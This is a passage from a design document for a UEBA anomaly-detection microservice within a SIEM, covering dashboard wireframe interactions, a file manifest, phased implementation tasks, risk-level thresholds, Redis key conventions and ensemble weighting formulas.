│  │  │ 8.7 HIGH │impossible_   │ 08:05     │ auth      │ open         │ [Ack] [Dismiss]│  │  │
│  │  │          │ travel       │           │           │              │ [Create Inc]  │  │  │
│  │  └──────────┴──────────────┴───────────┴───────────┴──────────────┴───────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                             │
└─────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 7.3 Wireframe Interactions

| Element | Interaction |
|---|---|
| **Score Timeline** | Multi-line chart (Holistic + per-axis). Hover tooltip shows exact scores + top feature contribution at that time bucket. Click a point to filter the event timeline to that time window. |
| **Risk Table** | Sortable by any column. Click row to open per-user detail panel. Color-coded risk level badge. Right-click context menu: "Create Incident", "Acknowledge Alerts", "View in SIEM". |
| **Per-User Detail Panel** | Slide-out from right, 600px wide. Four sections: summary cards, axis breakdown bar chart, event timeline (filterable by axis), active alerts list. |
| **Export** | Dropdown: "Export Risk Table (CSV)", "Export Alert Bundle (JSON)", "Download Evidence Events (CSV)". |

---

## 8. File Manifest

### 8.1 New Files — `backend/ueba-service/`

```
backend/ueba-service/
├── app/
│   ├── __init__.py
│   ├── main.py                                    # FastAPI application entrypoint
│   ├── core/
│   │   ├── __init__.py
│   │   ├── config.py                              # Pydantic Settings: Redis, PG, model paths, thresholds
│   │   ├── database.py                            # Async SQLAlchemy engine + session factory
│   │   └── redis.py                               # Redis async client + stream helpers
│   ├── api/
│   │   ├── __init__.py
│   │   ├── deps.py                                # Dependency injection: get_db, get_redis, get_model_registry
│   │   └── v1/
│   │       ├── __init__.py
│   │       ├── router.py                          # Aggregate router including all sub-routers
│   │       ├── ingest.py                          # POST /ingest/auth, /ingest/network, /ingest/data, /ingest/process
│   │       ├── scores.py                          # GET /users/{id}/score, GET /users/{id}/timeline
│   │       └── alerts.py                          # GET /alerts, PATCH /alerts/{alert_id}
│   ├── models/
│   │   ├── __init__.py
│   │   ├── events.py                              # AuthEvent, NetEvent, DataEvent, ProcEvent SQLAlchemy ORMs
│   │   ├── scores.py                              # UserScore SQLAlchemy ORM
│   │   ├── alerts.py                              # UebaAlert SQLAlchemy ORM
│   │   └── schemas.py                             # Pydantic request/response schemas
│   ├── services/
│   │   ├── __init__.py
│   │   ├── event_consumer.py                      # Redis stream consumer workers (4 axis goroutines)
│   │   ├── feature_engineering.py                 # Sliding window aggregator + feature vector builder
│   │   ├── models/
│   │   │   ├── __init__.py
│   │   │   ├── registry.py                        # ModelRegistry — load/serve/reload all 4 models
│   │   │   ├── zscore.py                          # ZScoreModel — per-feature μ/σ with population fallback
│   │   │   ├── isolation_forest.py                # IFModel — scikit-learn wrapper, train/predict
│   │   │   ├── lof.py                             # LOFModel — scikit-learn wrapper, train/predict
│   │   │   └── ensemble.py                        # EnsembleWeightedVote — axis-specific weight matrix
│   │   ├── anomaly_fuser.py                       # ScoreFuser — per-axis → holistic risk fusion
│   │   ├── alert_generator.py                     # AlertGenerator — threshold gate, evidence collection, publish
│   │   ├── retraining_scheduler.py                # APScheduler job: hourly retrain IF/LOF, recompute Z params
│   │   └── cold_start.py                          # ColdStartManager — population baseline, promotion logic
│   ├── utils/
│   │   ├── __init__.py
│   │   ├── geo.py                                 # Haversine distance, geo-velocity computation
│   │   ├── entropy.py                             # Shannon entropy, histogram bucket helpers
│   │   ├── fft.py                                 # FFT beacon regularity computation
│   │   └── bloom.py                               # Redis-backed Bloom filter for "new dst/obj" tracking
│   └── tasks/
│       ├── __init__.py
│       └── retrain.py                             # Celery task wrapper (optional, APScheduler primary)
├── tests/
│   ├── __init__.py
│   ├── conftest.py                                # Fixtures: test db, test redis, sample events
│   ├── test_ingest.py                             # POST /ingest/* endpoint tests
│   ├── test_scores.py                             # GET /users/* score/timeline tests
│   ├── test_alerts.py                             # GET /alerts, PATCH /alerts tests
│   ├── test_feature_engineering.py                # Feature vector computation unit tests
│   ├── test_models/
│   │   ├── __init__.py
│   │   ├── test_zscore.py
│   │   ├── test_isolation_forest.py
│   │   ├── test_lof.py
│   │   └── test_ensemble.py
│   ├── test_anomaly_fuser.py
│   ├── test_alert_generator.py
│   ├── test_geo.py
│   ├── test_entropy.py
│   ├── test_fft.py
│   └── test_cold_start.py
├── artifacts/
│   ├── models/                                    # Serialized model pickles (gitignored, generated at runtime)
│   │   ├── zscore_auth.json
│   │   ├── zscore_net.json
│   │   ├── zscore_data.json
│   │   ├── zscore_proc.json
│   │   ├── if_auth.pkl
│   │   ├── if_net.pkl
│   │   ├── if_data.pkl
│   │   ├── if_proc.pkl
│   │   ├── lof_auth.pkl
│   │   ├── lof_net.pkl
│   │   ├── lof_data.pkl
│   │   ├── lof_proc.pkl
│   │   └── ensemble_weights.json
│   └── training_logs/                             # Retraining metrics artifacts
├── alembic/
│   ├── alembic.ini
│   ├── env.py
│   ├── script.py.mako
│   └── versions/
│       └── 001_initial_schema.py                  # All 6 table migrations
├── Dockerfile
├── docker-compose.yml                             # ueba-service service definition
├── requirements.txt
├── pyproject.toml
└── README.md
```

### 8.2 Modified Files — Other Services

```
backend/siem-app/
├── app/
│   └── core/
│       └── config.py                              [MODIFY] — add REDIS_CHANNEL_UEBA_ALERTS listener (optional)

frontend/src/
├── pages/
│   └── Anomaly.tsx                                [MODIFY] — add UEBA stats cards, risk table, score timeline
├── components/
│   └── ueba/
│       ├── UebaStatsCards.tsx                     [NEW]    — 5 stat cards row
│       ├── UebaScoreTimeline.tsx                  [NEW]    — multi-line chart (holistic + 4 axes)
│       ├── UebaRiskTable.tsx                      [NEW]    — sortable entity risk table
│       ├── UebaUserDetailPanel.tsx                [NEW]    — slide-out detail with axis breakdown + events
│       ├── UebaAxisBreakdown.tsx                  [NEW]    — per-axis score + contrib features
│       ├── UebaEventTimeline.tsx                  [NEW]    — filterable event list
│       └── UebaAlertList.tsx                      [NEW]    — entity-scoped alert list
├── types/
│   └── api.ts                                     [MODIFY] — add UEBA score, alert, timeline types
└── lib/
    └── api.ts                                     [MODIFY] — add uebaApi client
```

---

## 9. Implementation Phases

### Phase 1 — Foundation & Ingestion (Week 1–2)

**Goal:** Stand up the microservice skeleton, implement all 4 ingestion endpoints, write events to PostgreSQL + Redis Streams, deploy the event consumer workers.

| Task | Deliverable |
|---|---|
| Scaffold FastAPI project with config, database, Redis | `app/main.py`, `core/config.py`, `core/database.py`, `core/redis.py` |
| Define all 6 SQLAlchemy ORM models | `models/events.py`, `models/scores.py`, `models/alerts.py` |
| Alembic initial migration | `alembic/versions/001_initial_schema.py` |
| Implement POST /ingest/auth, /ingest/network, /ingest/data, /ingest/process | `api/v1/ingest.py`, `models/schemas.py` |
| Implement generic event consumer worker (Redis stream → enrichment → PG) | `services/event_consumer.py` |
| Implement Redis sliding window buffer management | `services/feature_engineering.py` (window append + trim) |
| Integration tests for ingest + consumer | `tests/test_ingest.py` |
| Dockerfile + docker-compose service definition | `Dockerfile`, `docker-compose.yml` |

**Exit criteria:** All 4 ingest endpoints return 202. Ingested events appear in PostgreSQL within 500 ms. Redis streams contain ordered event entries.

### Phase 2 — Feature Engineering & Models (Week 3–5)

**Goal:** Implement the sliding window aggregator, all feature vectors, and the 4-model anomaly detection pipeline. Ensemble fusion + alert generation.

| Task | Deliverable |
|---|---|
| Implement feature vector builder for auth axis | `services/feature_engineering.py` — `compute_auth_features()` |
| Implement feature vector builder for network axis | `services/feature_engineering.py` — `compute_net_features()` |
| Implement feature vector builder for data axis | `services/feature_engineering.py` — `compute_data_features()` |
| Implement feature vector builder for process axis | `services/feature_engineering.py` — `compute_proc_features()` |
| Implement Z-score model with per-feature μ/σ tracking | `services/models/zscore.py` |
| Implement Isolation Forest model wrapper | `services/models/isolation_forest.py` |
| Implement LOF model wrapper | `services/models/lof.py` |
| Implement ensemble weighted vote fuser | `services/models/ensemble.py` |
| Implement anomaly score fuser (per-axis → holistic) | `services/anomaly_fuser.py` |
| Implement alert generator (threshold gate, evidence, Redis publish) | `services/alert_generator.py` |
| Implement utility modules (geo, entropy, FFT, bloom) | `utils/geo.py`, `utils/entropy.py`, `utils/fft.py`, `utils/bloom.py` |
| Unit tests for all feature engineering modules | `tests/test_feature_engineering.py` |
| Unit tests for all model wrappers | `tests/test_models/` |
| Unit tests for fuser + alert generator | `tests/test_anomaly_fuser.py`, `tests/test_alert_generator.py` |

**Exit criteria:** On each ingested event, a feature vector is computed within 200 ms. Z-score, IF, LOF, and ensemble produce consistent scores in [0, 1]. Alerts are generated when threshold exceeded. All utilities (geo velocity, FFT, entropy) return correct values.

### Phase 3 — APIs, Retraining & Cold Start (Week 6–7)

**Goal:** Implement the remaining REST APIs (score, timeline, alerts), the hourly retraining scheduler, and the cold-start baseline manager.

| Task | Deliverable |
|---|---|
| Implement GET /users/{id}/score | `api/v1/scores.py` |
| Implement GET /users/{id}/timeline | `api/v1/scores.py` |
| Implement GET /alerts | `api/v1/alerts.py` |
| Implement PATCH /alerts/{alert_id} | `api/v1/alerts.py` |
| Implement hourly retraining scheduler (APScheduler) | `services/retraining_scheduler.py` |
| Implement model serialization + version tracking | `services/models/registry.py` |
| Implement cold-start manager (population baseline, promotion) | `services/cold_start.py` |
| Implement model reload on scheduler tick | `services/models/registry.py` — `reload_if_new()` |
| Feature cache with Redis TTL (60 s) | `services/feature_engineering.py` — `cached_feature_vector()` |
| Integration tests for all API endpoints | `tests/test_scores.py`, `tests/test_alerts.py` |

**Exit criteria:** Score and timeline APIs return correct time-bucketed data. Alerts API supports filtering + pagination. Hourly retraining runs without errors. Cold-start users receive population baselines for first 24 hours. Model versioning works across reloads.

### Phase 4 — Frontend Integration & Hardening (Week 8–10)

**Goal:** Build the enhanced `/anomaly` page, wire up all API calls, add the per-user detail panel, and harden the system for production.

| Task | Deliverable |
|---|---|
| Build UebaStatsCards component | `frontend/src/components/ueba/UebaStatsCards.tsx` |
| Build UebaScoreTimeline component (multi-line chart) | `frontend/src/components/ueba/UebaScoreTimeline.tsx` |
| Build UebaRiskTable component | `frontend/src/components/ueba/UebaRiskTable.tsx` |
| Build UebaUserDetailPanel with axis breakdown | `frontend/src/components/ueba/UebaUserDetailPanel.tsx` |
| Build UebaAxisBreakdown component | `frontend/src/components/ueba/UebaAxisBreakdown.tsx` |
| Build UebaEventTimeline component | `frontend/src/components/ueba/UebaEventTimeline.tsx` |
| Build UebaAlertList component | `frontend/src/components/ueba/UebaAlertList.tsx` |
| Modify Anomaly.tsx page to integrate UEBA components | `frontend/src/pages/Anomaly.tsx` |
| Add TypeScript types for all UEBA API responses | `frontend/src/types/api.ts` |
| Add API client methods for all UEBA endpoints | `frontend/src/lib/api.ts` |
| Production hardening: rate limiting, input validation, error handling | `api/deps.py`, middleware |
| Performance benchmarks (p95 latency < 500 ms per ingest, < 200 ms per score query) | Benchmark suite |
| Load testing with 1000 events/s sustained across 4 axes | Integration / stress test |
| Documentation and runbook | `README.md` |

**Exit criteria:** Frontend displays live risk scores, timeline charts, and per-user details. All API endpoints respond within latency SLAs under load. Alert generation throughput matches ingestion rate. No data loss under Redis stream backpressure.

---

## Appendix A — Risk Level Mapping (Reference)

| Score Range | Level | Color | SLA |
|---|---|---|---|
| 0.00 – 0.30 | Low | 🟢 Green | No action required |
| 0.31 – 0.55 | Medium | 🟡 Yellow | Review within 24h |
| 0.56 – 0.79 | High | 🟠 Orange | Investigate within 1h |
| 0.80 – 1.00 | Critical | 🔴 Red | Immediate investigation |

## Appendix B — Redis Key Conventions

| Key Pattern | Type | TTL | Purpose |
|---|---|---|---|
| `ueba:stream:auth` | Stream | — | Auth event stream |
| `ueba:stream:net` | Stream | — | Network event stream |
| `ueba:stream:data` | Stream | — | Data event stream |
| `ueba:stream:proc` | Stream | — | Process event stream |
| `ueba:features:{entity_id}:auth` | String (JSON) | 60 s | Cached auth feature vector |
| `ueba:features:{entity_id}:net` | String (JSON) | 60 s | Cached net feature vector |
| `ueba:features:{entity_id}:data` | String (JSON) | 60 s | Cached data feature vector |
| `ueba:features:{entity_id}:proc` | String (JSON) | 60 s | Cached proc feature vector |
| `ueba:window:{entity_id}:auth` | Sorted Set | — | Auth event window (score = timestamp) |
| `ueba:window:{entity_id}:net` | Sorted Set | — | Net event window |
| `ueba:window:{entity_id}:data` | Sorted Set | — | Data event window |
| `ueba:window:{entity_id}:proc` | Sorted Set | — | Proc event window |
| `ueba:bloom:dst_ips:{entity_id}` | Bloom | 7 d | Seen destination IPs for "new_dst_ratio" |
| `ueba:bloom:objects:{entity_id}` | Bloom | 14 d | Seen objects for "new_obj_ratio" |
| `ueba:alerts:channel` | Pub/Sub | — | Alert notification channel |

## Appendix C — Ensemble Weight Learning

The ensemble weight matrix `W[i][j]` where `i ∈ {auth, net, data, proc}` and `j ∈ {zscore, if, lof}` is updated during each hourly retraining cycle using historical precision:

```
For each (axis, model) pair:
    precision = true_positives / (true_positives + false_positives)
    weight = max(0.05, precision / sum(precision_over_models))

Initial weights (before any feedback):
    auth:   [0.35, 0.40, 0.25]
    net:    [0.25, 0.45, 0.30]
    data:   [0.30, 0.40, 0.30]
    proc:   [0.25, 0.35, 0.40]

Per-axis fusion:
    axis_score = Σ_j W[axis][j] * model_j_score(axis)
```

Feedback labels come from analyst actions on alerts (acknowledge → true positive, dismiss → false positive). In the absence of labels (cold start), all models are weighted equally per axis. Precision is computed over a rolling 7-day window.
